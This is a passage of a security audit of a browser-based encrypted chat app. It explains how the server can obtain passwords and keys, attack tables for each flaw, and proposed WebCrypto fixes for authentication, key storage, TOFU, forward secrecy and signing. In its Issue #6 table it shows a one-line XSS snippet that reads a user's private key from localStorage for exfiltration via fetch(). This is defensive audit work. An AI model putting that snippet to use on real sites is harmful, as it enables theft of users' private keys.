
## Table of Contents

1. [Issue #1: Plaintext Password Sent to Server](#issue-1-plaintext-password-sent-to-server)
2. [Issue #2: Encrypted Private Key Box Uploaded to Server](#issue-2-encrypted-private-key-box-uploaded-to-server)
3. [Issue #3: Incomplete Key Verification — Server Can MITM](#issue-3-incomplete-key-verification--server-can-mitm)
4. [Issue #4: No Forward Secrecy](#issue-4-no-forward-secrecy)
5. [Issue #5: No Message Signing](#issue-5-no-message-signing)
6. [Issue #6: Secrets Stored in sessionStorage and localStorage](#issue-6-secrets-stored-in-sessionstorage-and-localstorage)
7. [Additional Finding: HTML Login Page Security Gaps](#additional-finding-html-login-page-security-gaps)
8. [Summary and Priority](#summary-and-priority)

---

## Issue #1: Plaintext Password Sent to Server

### What Is Wrong

The `verifyAccountPassword()` function (crypto.js, lines 734–744) sends the user's password **as plaintext** to the server in a POST request. The exact same password is used by `derivePasswordKey()` (lines 568–591) to derive the AES-256-GCM key that encrypts the user's private RSA key inside the "private key box." The server receives both the password AND the encrypted private key box (see Issue #2), giving it everything needed to decrypt the private key and read every message.

**Current code (lines 734–744):**
```javascript
async function verifyAccountPassword(password) {
    const response = await window.fetch('api', {
        method: 'POST',
        body: new URLSearchParams({
            action: 'verify_password',
            csrf_token: window.CSRF_TOKEN || '',
            password: String(password || '')   // ← PLAINTEXT PASSWORD TO SERVER
        })
    });
    return response.ok;
}
```

Additionally, the login form in `index.html` submits via `<form method="POST">` (line 39), sending the email and password as plaintext in the POST body directly to the server during authentication. This is the standard login flow, but it means the server always sees the raw password at least once.

**The HTML login form (index.html, lines 39–62):**
```html
<form method="POST" id="auth-form" class="auth-form-shell" data-auth-mode="login">
    <input type="hidden" name="csrf_token" value="...">
    <input type="email" name="email" ...>
    <input type="password" name="password" ...>
    <button type="submit">ورود</button>
</form>
```

### Why This Matters

This is the single most critical security flaw. It completely negates the E2EE (end-to-end encryption) claim. The password is the master key to everything — whoever has it can unlock the private key box, obtain the RSA private key, and decrypt every message ever sent to that user. By sending it to the server, you are handing the master key to the one party that should never have it.

### What This Enables (Attacks & Compromises)

| Attack | How It Works | Who Can Do It |
|---|---|---|
| **Server-side mass decryption** | Server stores the password (or a derivative). At any time, it uses the password to run PBKDF2 → AES-GCM decrypt on the private key box → obtains the RSA private key → decrypts all messages for that user. | Developer, anyone with server/database access |
| **Server-side logging exposure** | Web servers (Nginx, Apache) can be configured to log POST request bodies. Access logs or error logs may contain the raw password. Any admin, support staff, or attacker with log access obtains passwords silently. | Hosting staff, server admin, anyone who breaches the server |
| **TLS termination interception** | Hostiran terminates TLS at their load balancer. Between the TLS termination point and the application server, the HTTP request is in plaintext within Hostiran's infrastructure. Network monitoring equipment at the hosting provider captures passwords. | Hosting provider, anyone with network access at the data center |
| **Insider threat** | A single rogue employee at Hostiran or a single compromised SSH key gives an attacker full password access for every user. | Any insider at the hosting company |

### How to Fix It

The fundamental principle: **the server must never receive any value from which the private key box's encryption key can be derived.**

#### Fix A — Client-Side Auth Hash (Minimum Viable Fix)

Derive **two separate keys** from the password using different salts/contexts:
- **Auth key** — a hash sent to the server for authentication (cannot decrypt the private key box)
- **Encryption key** — used only in the browser to encrypt/decrypt the private key box (never sent anywhere)

**Step 1: Client-side — replace `verifyAccountPassword()`:**

```javascript
// Derive a verification hash that is cryptographically independent
// from the PBKDF2 key used for the private key box.
// The different salt ('afteru-auth-v1:' prefix) ensures the auth hash
// cannot be used to derive the private key box's wrapping key.
async function deriveAuthHash(password, email) {
    const baseKey = await window.crypto.subtle.importKey(
        'raw',
        textEncoder.encode(String(password)),
        'PBKDF2',
        false,
        ['deriveBits']
    );
    const hashBytes = new Uint8Array(await window.crypto.subtle.deriveBits(
        {
            name: 'PBKDF2',
            salt: textEncoder.encode('afteru-auth-v1:' + normalizeEmail(email)),
            iterations: PBKDF2_ITERATIONS,
            hash: 'SHA-256'
        },
        baseKey,
        256
    ));
    return bytesToBase64(hashBytes);
}

async function verifyAccountPassword(password) {
    const email = normalizeEmail(
        window.CURRENT_USER_CRYPTO && window.CURRENT_USER_CRYPTO.email
    );
    const authHash = await deriveAuthHash(password, email);

    const response = await window.fetch('api', {
        method: 'POST',
        body: new URLSearchParams({
            action: 'verify_password',
            csrf_token: window.CSRF_TOKEN || '',
            auth_hash: authHash   // ← DERIVED HASH, not the plaintext password
        })
    });
    return response.ok;
}
```

**Step 2: Client-side — modify the login form submission:**

Instead of submitting the form directly (which sends the password as POST data), intercept the form submission and send the auth hash instead:

```javascript
document.addEventListener('DOMContentLoaded', () => {
    const authForm = document.getElementById('auth-form');
    if (authForm) {
        authForm.addEventListener('submit', async (event) => {
            event.preventDefault();

            const emailField = authForm.querySelector('input[name="email"]:not(:disabled)');
            const passwordField = authForm.querySelector('input[name="password"]:not(:disabled)');
            const csrfField = authForm.querySelector('input[name="csrf_token"]');
            const modeField = authForm.querySelector('input[name="auth_mode"]');

            const email = emailField ? emailField.value : '';
            const password = passwordField ? passwordField.value : '';

            if (!email || !password) return;

            // Save password in memory for crypto.js to use later
            savePendingPassword(email, password);

            // Derive the auth hash client-side
            const authHash = await deriveAuthHash(password, email);

            // Send the hash, NOT the plaintext password
            const response = await fetch('api', {
                method: 'POST',
                body: new URLSearchParams({
                    action: modeField ? modeField.value : 'login',
                    csrf_token: csrfField ? csrfField.value : '',
                    email: email,
                    auth_hash: authHash
                    // password field is NOT sent
                })
            });

            if (response.ok) {
                window.location.reload();
            } else {
                // Show error to user
            }
        });
    }
});
```

**Step 3: Server-side changes required:**

1. **Registration:** When a new user registers, receive `auth_hash` (not plaintext password). Store it after an additional server-side hash: `bcrypt(auth_hash)` or `argon2id(auth_hash)`. This double hashing ensures that even if the database is leaked, the auth hash cannot be used directly.
2. **Login:** Receive `auth_hash`, compare against stored `bcrypt(auth_hash)`.
3. **Password verification (crypto unlock):** Same — receive and compare `auth_hash`.
4. **Remove all server-side code** that receives, processes, or logs the plaintext password field.

**Mathematical guarantee:** Because the auth hash uses a different PBKDF2 salt (`'afteru-auth-v1:' + email`) than the private key box (which uses a random 16-byte salt), knowing the auth hash does NOT allow computing the private key box's wrapping key. They are cryptographically independent derivations.

#### Fix B — Best Practice (SRP-6a Protocol)

SRP (Secure Remote Password) is a zero-knowledge proof protocol where the server never learns **anything** that could be used to derive the password, not even a hash:

- npm package: `secure-remote-password`
- The server stores a "verifier" derived from the password, but the verifier cannot be used to impersonate the user or derive the password
- Authentication happens via a mathematical challenge-response that proves knowledge of the password without revealing it

SRP is used by Apple iCloud, 1Password, and ProtonMail. It is the gold standard for this exact problem.

---

## Issue #2: Encrypted Private Key Box Uploaded to Server

### What Is Wrong

The `postKeyMaterial()` function (crypto.js, lines 718–731) uploads the user's **encrypted private key box** to the server. This box contains the user's RSA private key, encrypted with AES-256-GCM using a key derived from the user's password via PBKDF2.

**Current code (lines 718–731):**
```javascript
async function postKeyMaterial(action, publicKey, privateKeyBox) {
    const response = await window.fetch('api', {
        method: 'POST',
        body: new URLSearchParams({
            action: action,
            csrf_token: window.CSRF_TOKEN || '',
            public_key: JSON.stringify(publicKey),
            private_key_box: JSON.stringify(privateKeyBox)  // ← ENCRYPTED PRIVATE KEY TO SERVER
        })
    });

    if (!response.ok) {
        throw new Error('...');
    }
}
```

The private key box JSON structure contains:
```json
{
    "version": "pbkdf2-aes-gcm-v1",
    "salt": "<base64 16-byte salt>",
    "iv": "<base64 12-byte IV>",
    "ciphertext": "<base64 encrypted RSA private key JWK>",
    "iterations": 210000
}
```

This gives the server **everything** an attacker needs to attempt offline password cracking: the salt, IV, iteration count, and ciphertext. The only missing piece is the password — which the server also receives due to Issue #1.

### Why This Matters

Even if Issue #1 is fixed (password never sent to server), uploading the private key box still gives the server a target for **offline brute-force attacks**. The server (or anyone who obtains the database) can run billions of PBKDF2 + AES-GCM attempts against each user's box. 210,000 PBKDF2-SHA256 iterations provides meaningful protection against casual attackers, but nation-state actors with GPU clusters or dedicated hardware (e.g., Iranian intelligence services) can crack weak passwords (under 10 characters, dictionary words, common patterns) in hours to days.

The core issue: **there is zero reason for the server to have the encrypted private key.** In a properly designed E2EE system, the server only stores public keys and encrypted message blobs. The private key never leaves the client device.

### What This Enables (Attacks & Compromises)

| Attack | How It Works | Who Can Do It |
|---|---|---|
| **Instant decryption (combined with Issue #1)** | Server has the plaintext password + the encrypted private key box. It runs PBKDF2 with the known password and known salt → derives the AES-GCM key → decrypts the private key box → obtains the RSA private key → decrypts all messages. Total time: milliseconds. | Developer, server admin |
| **Offline brute-force (even if Issue #1 is fixed)** | Attacker extracts private key boxes from the database. For each user, they try common passwords against `PBKDF2(candidate, salt, 210000) → AES-GCM-decrypt(ciphertext)`. A successful decryption (AES-GCM auth tag validates) reveals the private key. | Anyone who obtains the database (government seizure, breach, insider) |
| **Password-strength-dependent security** | Users who choose passwords like `123456`, `password`, their phone number, or Farsi dictionary words are trivially crackable even with 210K iterations. The system's security is only as strong as the weakest user's password. | Any attacker with brute-force capability |
| **Future technology threat** | The encrypted key boxes sit in the database indefinitely. As hardware improves and costs decrease, boxes that are infeasible to crack today may become crackable in 2–5 years. | Future attackers with better hardware |
| **"Seize now, crack later"** | Government seizes the database today. Even if they can't crack all passwords immediately, they store the key boxes and periodically attempt cracking as new tools or wordlists become available. | State-level adversaries |

### How to Fix It

#### Fix A — Store Private Key Box Only in the Browser (Recommended)

The private key box should be stored in `localStorage` or `IndexedDB` on the user's device. The server should never receive it.

**Step 1: Replace server upload with local storage:**

```javascript
// Save the private key box LOCALLY, not on the server
function savePrivateKeyBoxLocally(email, privateKeyBox) {
    const storageKey = 'e2ee_pkb_' + normalizeEmail(email);
    try {
        window.localStorage.setItem(storageKey, JSON.stringify(privateKeyBox));
    } catch (error) {
        // Handle storage quota issues
        throw createCryptoError('storage-full', 'فضای ذخیره‌سازی مرورگر پر است.');
    }
}

function loadPrivateKeyBoxLocally(email) {
    const storageKey = 'e2ee_pkb_' + normalizeEmail(email);
    try {
        const raw = window.localStorage.getItem(storageKey);
        if (!raw) return null;
        const box = JSON.parse(raw);
        return validatePrivateKeyBoxShape(box);
    } catch (error) {
        return null;
    }
}

function removePrivateKeyBoxLocally(email) {
    const storageKey = 'e2ee_pkb_' + normalizeEmail(email);
    try {
        window.localStorage.removeItem(storageKey);
    } catch (error) {
        // Ignore
    }
}
```

**Step 2: Modify `postKeyMaterial()` to only send the public key:**

```javascript
async function postKeyMaterial(action, publicKey) {
    const response = await window.fetch('api', {
        method: 'POST',
        body: new URLSearchParams({
            action: action,
            csrf_token: window.CSRF_TOKEN || '',
            public_key: JSON.stringify(publicKey)
            // private_key_box is NO LONGER sent to the server
        })
    });

    if (!response.ok) {
        throw new Error('ذخیره کلید عمومی روی سرور انجام نشد.');
    }
}
```

**Step 3: Modify `ensureCurrentUserReady()` to load from local storage:**

Instead of reading `currentUser.privateKeyBox` (from the server), load from localStorage:

```javascript
const storedPrivateKeyBox = loadPrivateKeyBoxLocally(email);
// Instead of: validatePrivateKeyBoxShape(currentUser.privateKeyBox)
```

**Step 4: Server-side — remove private key box storage:**

- Drop the `private_key_box` column/field from the database
- Only store: user identity (email hash or ID), public key JWK, encrypted message blobs
- The server should never have any data that can decrypt messages

#### Fix B — Multi-Device Support via Device Linking

Since the private key box is no longer on the server, users can't log in from a new device automatically. Implement a **device-linking protocol**:

1. User opens the app on their **new device** and sees a QR code
2. The QR code contains a one-time X25519 public key + a pairing token
3. On the **existing device**, user scans the QR code
4. Existing device performs X25519 key agreement with the new device's one-time public key
5. Existing device encrypts the private key with the shared secret and pushes it through the server
6. New device receives the blob, decrypts it with its one-time private key
7. Server only sees an opaque encrypted blob — it cannot decrypt it

```javascript
// New device generates a one-time key pair for pairing
async function generatePairingKeyPair() {
    return window.crypto.subtle.generateKey(
        { name: 'ECDH', namedCurve: 'P-256' },
        true,
        ['deriveBits']
    );
}

// Existing device encrypts private key for transfer
async function encryptForDeviceTransfer(myPrivateJwk, theirPairingPublicKey, myPairingPrivateKey) {
    const sharedBits = await window.crypto.subtle.deriveBits(
        { name: 'ECDH', public: theirPairingPublicKey },
        myPairingPrivateKey,
        256
    );
    const transferKey = await window.crypto.subtle.importKey(
        'raw', sharedBits, { name: 'AES-GCM' }, false, ['encrypt']
    );
    const iv = window.crypto.getRandomValues(new Uint8Array(12));
    const ciphertext = await window.crypto.subtle.encrypt(
        { name: 'AES-GCM', iv: iv },
        transferKey,
        textEncoder.encode(JSON.stringify(myPrivateJwk))
    );
    return {
        iv: bytesToBase64(new Uint8Array(iv)),
        ciphertext: bytesToBase64(new Uint8Array(ciphertext))
    };
}
```

---

## Issue #3: Incomplete Key Verification — Server Can MITM

### What Is Wrong

Recently, the `getPublicKeyFingerprint()` and `getPublicKeyFingerprintRaw()` functions have been added and exposed on the `ChatCrypto` API. This means the **capability** to compute fingerprints exists in the code.

**However, three critical pieces are still missing:**

1. **No TOFU (Trust On First Use):** The client does not store a contact's public key locally when first encountered. Every time the page loads, public keys come fresh from the server. The server can swap keys at any time without detection.

2. **No key change warning:** If the server replaces a contact's public key (e.g., because the government ordered it), the user sees absolutely nothing. There is no comparison between "key I saw last time" and "key I see now."

3. **Unknown if fingerprints are displayed in the UI:** The functions exist in JavaScript, but there is no evidence they are actually called and displayed anywhere the user can see them. A fingerprint function that is never shown to users provides zero protection.

### Why This Matters

Key verification is what stops a **man-in-the-middle (MITM) attack** by the server. Without it, the server is a silent, invisible intermediary that can read all messages by swapping public keys. This wholly defeats E2EE — the server decides whose key you encrypt to, and it can substitute its own key at any time.

This is not a theoretical attack. It is the **standard technique** used by surveillance systems to intercept encrypted communications. The Chinese Golden Shield, the Kazakh MITM certificate, and many commercial "lawful interception" products work exactly this way.

### What This Enables (Attacks & Compromises)

| Attack | How It Works | Who Can Do It |
|---|---|---|
| **Classic MITM** | User A asks the server for User B's public key. Server returns a key it controls instead of User B's real key. User A encrypts with the fake key. Server decrypts with its private key, reads the message, re-encrypts with User B's real key, and forwards. Neither party knows. | Server operator, anyone who controls the server |
| **Selective real-time surveillance** | During politically sensitive periods (protests, elections), the server selectively intercepts specific users' keys. Messages are decrypted, analyzed, and forwarded in real time. | State intelligence services |
| **Undetectable to users** | Because there is no key verification, no fingerprint display, and no key change alerts, the user has absolutely no way to know their messages are being read. The UI shows "encryption active" regardless. | N/A — this is the fundamental design gap |

### How to Fix It

Three components are needed — all three must be implemented for this fix to be effective:

#### Component 1: Display Fingerprints in the UI

The `getPublicKeyFingerprint()` function already exists. It must be called and displayed prominently in the chat interface.

```javascript
// Example: Show fingerprint in a "Security Info" panel for each conversation
async function showSecurityInfo(myPublicJwk, theirPublicJwk, theirEmail) {
    const myFingerprint = await ChatCrypto.getPublicKeyFingerprint(myPublicJwk);
    const theirFingerprint = await ChatCrypto.getPublicKeyFingerprint(theirPublicJwk);

    // Display in a modal or panel:
    // "Your key fingerprint: A1B2 C3D4 E5F6 ..."
    // "Their key fingerprint: 7890 ABCD EF12 ..."
    // "Compare these numbers with your contact via phone call or in person"
}
```

Users should be able to tap/click a lock icon or "Security Info" button within any conversation to see both fingerprints.

#### Component 2: TOFU — Trust On First Use

Store each contact's public key locally the first time it is seen. On subsequent sessions, compare the server-provided key against the stored one.

```javascript
const TRUSTED_KEYS_STORAGE = 'e2ee_trusted_keys';

function loadTrustedKeys() {
    try {
        const raw = window.localStorage.getItem(TRUSTED_KEYS_STORAGE);
        return raw ? JSON.parse(raw) : {};
    } catch (e) {
        return {};
    }
}

function saveTrustedKeys(trustedKeys) {
    try {
        window.localStorage.setItem(TRUSTED_KEYS_STORAGE, JSON.stringify(trustedKeys));
    } catch (e) {
        // Handle storage error
    }
}

async function verifyContactKey(contactEmail, serverProvidedPublicJwk) {
    const normalizedEmail = normalizeEmail(contactEmail);
    const trustedKeys = loadTrustedKeys();
    const currentFingerprint = await getPublicKeyFingerprintRaw(serverProvidedPublicJwk);

    if (!trustedKeys[normalizedEmail]) {
        // First contact: store and trust
        trustedKeys[normalizedEmail] = {
            fingerprint: currentFingerprint,
            firstSeen: Date.now(),
            publicJwk: serverProvidedPublicJwk
        };
        saveTrustedKeys(trustedKeys);
        return { trusted: true, isNew: true };
    }

    // Returning contact: compare fingerprints
    if (trustedKeys[normalizedEmail].fingerprint === currentFingerprint) {
        return { trusted: true, isNew: false };
    }

    // KEY CHANGED — possible MITM!
    return {
        trusted: false,
        isNew: false,
        previousFingerprint: trustedKeys[normalizedEmail].fingerprint,
        currentFingerprint: currentFingerprint,
        firstSeen: trustedKeys[normalizedEmail].firstSeen
    };
}
```

#### Component 3: Key Change Warning

When `verifyContactKey()` returns `trusted: false`, display a **prominent, blocking warning** that the user cannot dismiss without explicit action:

```javascript
async function onContactKeyReceived(contactEmail, publicJwk) {
    const result = await verifyContactKey(contactEmail, publicJwk);

    if (!result.trusted) {
        // CRITICAL WARNING — display a full-screen modal
        const userChoice = await showKeyChangeWarning(contactEmail, result);

        if (userChoice === 'accept') {
            // User explicitly accepts the new key
            const trustedKeys = loadTrustedKeys();
            trustedKeys[normalizeEmail(contactEmail)] = {
                fingerprint: result.currentFingerprint,
                firstSeen: Date.now(),
                publicJwk: publicJwk
            };
            saveTrustedKeys(trustedKeys);
        } else {
            // User rejected — do NOT send messages with this key
            throw new Error('کلید امنیتی مخاطب تغییر کرده و تأیید نشد.');
        }
    }
}
```

The warning text should be clear and alarming:

> **⚠️ هشدار امنیتی: کلید رمزنگاری این مخاطب تغییر کرده است.**
>
> این ممکن است به این دلیل باشد که مخاطب شما حساب خود را بازسازی کرده، یا ممکن است کسی در حال شنود مکالمات شما باشد.
>
> لطفاً قبل از ادامه، اثر انگشت کلید را با مخاطب خود از طریق تماس تلفنی یا حضوری مقایسه کنید.

---

## Issue #4: No Forward Secrecy

### What Is Wrong

The system uses **static, long-lived RSA-3072 keypairs** (crypto.js, lines 693–715). Each user has one RSA keypair that is used to decrypt **every message ever sent to them**. The same private key decrypts the first message from registration day and the last message sent today. There is no ephemeral key exchange, no session keys, and no ratcheting.

**Current code (lines 693–703):**
```javascript
const pair = await window.crypto.subtle.generateKey(
    {
        name: 'RSA-OAEP',
        modulusLength: 3072,
        publicExponent: new Uint8Array([1, 0, 1]),
        hash: 'SHA-256'
    },
    true,
    ['encrypt', 'decrypt']
);
```

**How messages are currently encrypted (lines 925–960):**
Each message uses a fresh random AES-256-GCM content key (good), but that content key is wrapped using the recipient's **static** RSA public key (bad). The wrapped content key is stored alongside the ciphertext. Anyone who obtains the RSA private key can unwrap every content key and decrypt every message.

### Why This Matters

Forward secrecy (also called "perfect forward secrecy" or PFS) is the property that **compromising today's key does not reveal yesterday's messages**. Without it, a single key compromise — whether through brute force, device seizure, legal compulsion, or a software bug — exposes the **entire conversation history** retroactively.

This is especially critical for users in Iran where:
- Devices may be seized at border crossings, airports, or during arrests
- The government may demand keys under duress or legal threats
- Encrypted traffic is routinely recorded by state infrastructure and stored for later analysis
- Users may need their past conversations to remain secret for years or decades

Every major secure messenger (Signal, WhatsApp, Wire, Element/Matrix) uses forward secrecy for precisely this reason.

### What This Enables (Attacks & Compromises)

| Attack | How It Works | Who Can Do It |
|---|---|---|
| **Retroactive bulk decryption** | Attacker obtains a user's RSA private key (by any means). They can now decrypt every message ever sent to that user — days, months, or years of conversation history. There is no time limit; all historical messages are decryptable. | Anyone who eventually gets the private key |
| **"Record now, decrypt later"** | Iranian intelligence records all encrypted traffic to/from afteru.ir (trivial since it's hosted in Iran). They store the ciphertext. Years later, when they obtain the key (court order, device seizure, password crack, quantum computing), they decrypt everything retroactively. | State-level adversaries |
| **Device seizure at border** | A user is stopped at an airport. Their device is confiscated. The private key (stored in localStorage or sessionStorage) is extracted. All past messages — including messages exchanged years ago with other people — are now readable. | Law enforcement, border control |
| **No damage containment** | If forward secrecy existed, compromising a key would only reveal messages from a short window (minutes to hours). Without it, one compromise = total exposure. | N/A — architectural limitation |
| **Coercion under duress** | User is pressured (physically or legally) to reveal their password. With forward secrecy, even revealing the current key only exposes recent messages. Without it, revealing the password exposes everything back to day one. | Coercive interrogation |

### How to Fix It

#### Approach A — Per-Message Ephemeral ECDH (Minimum Viable)

For each message, the sender generates a fresh ephemeral ECDH key pair. The message's AES content key is derived from the ephemeral shared secret rather than wrapped with the static RSA key.

```javascript
// Sender generates a fresh ephemeral key pair for each message
async function generateEphemeralKeyPair() {
    return window.crypto.subtle.generateKey(
        { name: 'ECDH', namedCurve: 'P-256' },
        true,
        ['deriveBits']
    );
}

// Derive a message-specific content key from ECDH shared secret
async function deriveMessageKey(myEphemeralPrivateKey, theirStaticPublicKey) {
    const sharedBits = await window.crypto.subtle.deriveBits(
        { name: 'ECDH', public: theirStaticPublicKey },
        myEphemeralPrivateKey,
        256
    );

    // Use HKDF to derive the actual AES key (adds domain separation)
    const sharedKeyMaterial = await window.crypto.subtle.importKey(
        'raw', sharedBits, 'HKDF', false, ['deriveKey']
    );
    return window.crypto.subtle.deriveKey(
        {
            name: 'HKDF',
            hash: 'SHA-256',
            salt: new Uint8Array(32),  // Can use a fixed or per-conversation salt
            info: textEncoder.encode('afteru-message-key-v1')
        },
        sharedKeyMaterial,
        { name: 'AES-GCM', length: 256 },
        false,
        ['encrypt', 'decrypt']
    );
}

// Modified message format includes the ephemeral public key
// The recipient uses their static private key + sender's ephemeral public key
// to derive the same shared secret and decrypt
async function encryptWithForwardSecrecy(recipientStaticPublicKey, plaintext) {
    const ephemeral = await generateEphemeralKeyPair();
    const ephemeralPublicJwk = await window.crypto.subtle.exportKey('jwk', ephemeral.publicKey);

    const messageKey = await deriveMessageKey(ephemeral.privateKey, recipientStaticPublicKey);
    const iv = window.crypto.getRandomValues(new Uint8Array(12));
    const ciphertext = await window.crypto.subtle.encrypt(
        { name: 'AES-GCM', iv: iv },
        messageKey,
        textEncoder.encode(plaintext)
    );

    // The ephemeral private key is discarded after this function returns.
    // It existed only in memory, briefly, for this one message.
    // Even if the recipient's static key is later compromised,
    // the ephemeral private key no longer exists → this message cannot be decrypted.

    return {
        version: 'e2ee-ecdh-v1',
        ephemeralPublicKey: ephemeralPublicJwk,  // Sent alongside the message
        iv: bytesToBase64(new Uint8Array(iv)),
        ciphertext: bytesToBase64(new Uint8Array(ciphertext))
    };
}
```

**Key point:** After the message is encrypted, the ephemeral private key is garbage-collected. It no longer exists anywhere. Even if the recipient's static private key is later compromised, the attacker cannot recreate the ephemeral key → cannot derive the shared secret → cannot decrypt this message.

**This is why it's called "forward secrecy" — security moves forward in time. Past messages remain secure regardless of future compromises.**

#### Approach B — Full Signal Protocol (Best Practice)

The Signal Protocol (X3DH + Double Ratchet) provides:
- Forward secrecy per message
- Break-in recovery (if a current key is compromised, future messages become secure again after a few exchanges)
- Message ordering guarantees

**Libraries:** `libsignal-protocol-javascript` (Signal's official library), or `olm`/`megolm` (Matrix's equivalent).

This is a larger engineering effort but is the industry gold standard for this exact use case: asynchronous messaging between two parties where one may be offline.

---

## Issue #5: No Message Signing

### What Is Wrong

Messages are encrypted with AES-256-GCM, which provides authenticity of the ciphertext (the recipient can verify the ciphertext wasn't tampered with). However, **there is no cryptographic proof of who sent the message**. The `encryptMessageForMany()` function (lines 900–965) produces a message blob that contains ciphertext, IV, and per-recipient wrapped keys — but no digital signature from the sender.

**Current message format (line 958–963):**
```javascript
return {
    version: MESSAGE_VERSION,
    ciphertext: bytesToBase64(ciphertext),
    iv: bytesToBase64(iv),
    keys: keys
    // No signature field
    // No sender authentication
};
```

### Why This Matters

Without message signing, the server (or any party that controls the message relay) can **create fake messages that appear to come from any user**. The recipient has no way to cryptographically verify that a message was actually authored by the claimed sender. AES-GCM only proves the ciphertext wasn't modified — it does NOT prove who created it.

### What This Enables (Attacks & Compromises)

| Attack | How It Works | Who Can Do It |
|---|---|---|
| **Message forgery** | The server creates a message "from" User A containing any content it wants. User B decrypts it and believes User A sent it. The server encrypts with User B's public key (which it has), so the decryption succeeds perfectly. | Server operator |
| **Evidence fabrication / framing** | Government instructs the server to inject incriminating messages into a target's conversation. These messages appear in the UI as coming from a real contact. They can be used as fabricated "evidence" in legal proceedings. | Government via server operator |
| **Entrapment** | Fake messages are injected to provoke a response from the target. The response is genuine and can be used against them. The initial fabricated message is untraceable because there is no signature to prove its origin. | Intelligence services |
| **Social manipulation** | Server selectively drops real messages and injects modified versions. For example, changing "I'll be at the protest at 3pm" to "Don't go to the protest" — without either party detecting the manipulation. | Server operator |
| **Conversation manipulation** | Server deletes certain messages and replaces them with different content, altering the entire perceived conversation. Since there is no signing chain, the recipient cannot detect that messages were substituted. | Anyone with server access |
| **Repudiation attacks** | Because no message is signed, neither party can prove to a third party what was actually communicated. This can be used to deny commitments, agreements, or admissions. | Either party in the conversation |

### How to Fix It

#### Step 1: Generate a Signing Keypair Per User

Add an ECDSA keypair alongside the existing RSA encryption keypair:

```javascript
async function generateSigningKeyPair() {
    const pair = await window.crypto.subtle.generateKey(
        {
            name: 'ECDSA',
            namedCurve: 'P-256'
        },
        true,
        ['sign', 'verify']
    );

    return {
        signingPublicKey: pair.publicKey,
        signingPrivateKey: pair.privateKey,
        signingPublicJwk: await window.crypto.subtle.exportKey('jwk', pair.publicKey),
        signingPrivateJwk: await window.crypto.subtle.exportKey('jwk', pair.privateKey)
    };
}
```

The signing public key is uploaded to the server (so recipients can verify). The signing private key is stored locally only (like the encryption private key).

#### Step 2: Sign Every Message Before Encryption

```javascript
async function signMessage(signingPrivateKey, plaintextBytes) {
    const signature = await window.crypto.subtle.sign(
        { name: 'ECDSA', hash: 'SHA-256' },
        signingPrivateKey,
        plaintextBytes
    );
    return bytesToBase64(new Uint8Array(signature));
}
```

#### Step 3: Include the Signature in the Message

```javascript
// Modified encryptMessageForMany:
const plaintextBytes = textEncoder.encode(String(plaintext));

// Sign the plaintext BEFORE encryption
const signature = await signMessage(ready.signingPrivateKey, plaintextBytes);

// Encrypt as before
const ciphertext = new Uint8Array(await window.crypto.subtle.encrypt(
    { name: 'AES-GCM', iv: iv },
    contentKey,
    plaintextBytes
));

return {
    version: 'e2ee-v2',          // Version bump to indicate signed messages
    ciphertext: bytesToBase64(ciphertext),
    iv: bytesToBase64(iv),
    keys: keys,
    signature: signature,         // ← NEW: proves who sent this message
    senderEmail: ready.email      // ← Recipient looks up sender's verification key
};
```

#### Step 4: Verify the Signature After Decryption

```javascript
async function verifySignature(senderVerifyKey, plaintextBytes, signatureBase64) {
    try {
        return await window.crypto.subtle.verify(
            { name: 'ECDSA', hash: 'SHA-256' },
            senderVerifyKey,
            base64ToBytes(signatureBase64),
            plaintextBytes
        );
    } catch (error) {
        return false;
    }
}

// In decryptMessage():
const plaintext = await window.crypto.subtle.decrypt(...);
const plaintextBytes = new Uint8Array(plaintext);

// Get the sender's signing public key (from server, verified via TOFU)
const senderVerifyKey = await importSigningVerifyKey(messageRow.senderSigningPublicJwk);
const isAuthentic = await verifySignature(senderVerifyKey, plaintextBytes, messageRow.signature);

if (!isAuthentic) {
    return '⚠️ امضای این پیام معتبر نیست — ممکن است جعلی باشد.';
}

return textDecoder.decode(plaintextBytes);
```

---

## Issue #6: Secrets Stored in sessionStorage and localStorage

### What Is Wrong

The current code stores sensitive cryptographic material in two browser storage mechanisms that are accessible to any JavaScript running on the same origin:

**1. Plaintext password in sessionStorage (lines 297–312):**
```javascript
function savePendingPassword(email, password) {
    pendingPasswordCache = {
        email: normalizeEmail(email),
        password: String(password)         // ← in-memory (good)
    };

    writeSession(PENDING_AUTH_KEY, JSON.stringify({
        email: normalizeEmail(email),
        password: String(password),        // ← ALSO in sessionStorage (bad)
        expiresAt: Date.now() + PENDING_PASSWORD_TTL_MS
    }));
    ...
}
```

**2. Raw RSA private key JWK in sessionStorage (lines 361–374):**
```javascript
function saveUnlockedPrivateJwk(email, jwk) {
    writeSession(PRIVATE_EMAIL_KEY, normalizedEmail);
    writeSession(PRIVATE_JWK_KEY, JSON.stringify(normalizedJwk));  // ← private key in sessionStorage
    ...
}
```

**3. Raw RSA private key JWK in localStorage with 12-hour TTL (lines 371–374):**
```javascript
    writeLocal(PRIVATE_PERSISTED_STATE_KEY, JSON.stringify({
        email: normalizedEmail,
        jwk: normalizedJwk,          // ← private key in localStorage (persists across sessions!)
        expiresAt: Date.now() + PRIVATE_JWK_PERSIST_TTL_MS  // 12 hours
    }));
```

**Combined with findings from the HTML:** The index page has NO Content-Security-Policy header and the `<script>` tag for crypto.js has NO Subresource Integrity (SRI) attribute:

```html
<script src="assets/crypto.js?v=1775923876"></script>
<!-- No integrity= attribute, no CSP header restricting script sources -->
```

Additionally, there are inline `<script>` blocks with a `nonce` attribute (`HBVgpmPDgaZapm8aVK74BrYz`), suggesting some CSP is intended but the nonce is static and visible in the page source. A proper CSP nonce must be unique per request.

### Why This Matters

`sessionStorage` and `localStorage` are accessible to **any JavaScript running on the same origin**. This includes:
- Scripts injected via XSS vulnerabilities
- Scripts injected by the hosting provider (Hostiran) modifying the served HTML
- Malicious browser extensions with broad permissions
- Scripts injected via compromised CDN resources

`localStorage` is worse than `sessionStorage` because it persists across browser sessions — the private key survives closing and reopening the browser, rebooting the computer, and remains on disk for up to 12 hours. On a shared computer, public terminal, or seized device, this is a direct key recovery vector.

The lack of CSP headers and SRI on the crypto.js script tag means there is **no browser-level defense** against malicious script injection. The hosting provider could modify `crypto.js` to include a few lines that exfiltrate sessionStorage/localStorage contents to an external endpoint — the browser would execute it without complaint.

### What This Enables (Attacks & Compromises)

| Attack | How It Works | Who Can Do It |
|---|---|---|
| **XSS → private key theft** | A single XSS vulnerability anywhere on the page allows: `JSON.parse(localStorage.getItem('chat_unlocked_private_state')).jwk` → complete RSA private key in JSON format. Attacker exfiltrates it via `fetch()` to their server. Total time: 1 line of JavaScript, instant. | Any attacker who finds an XSS flaw |
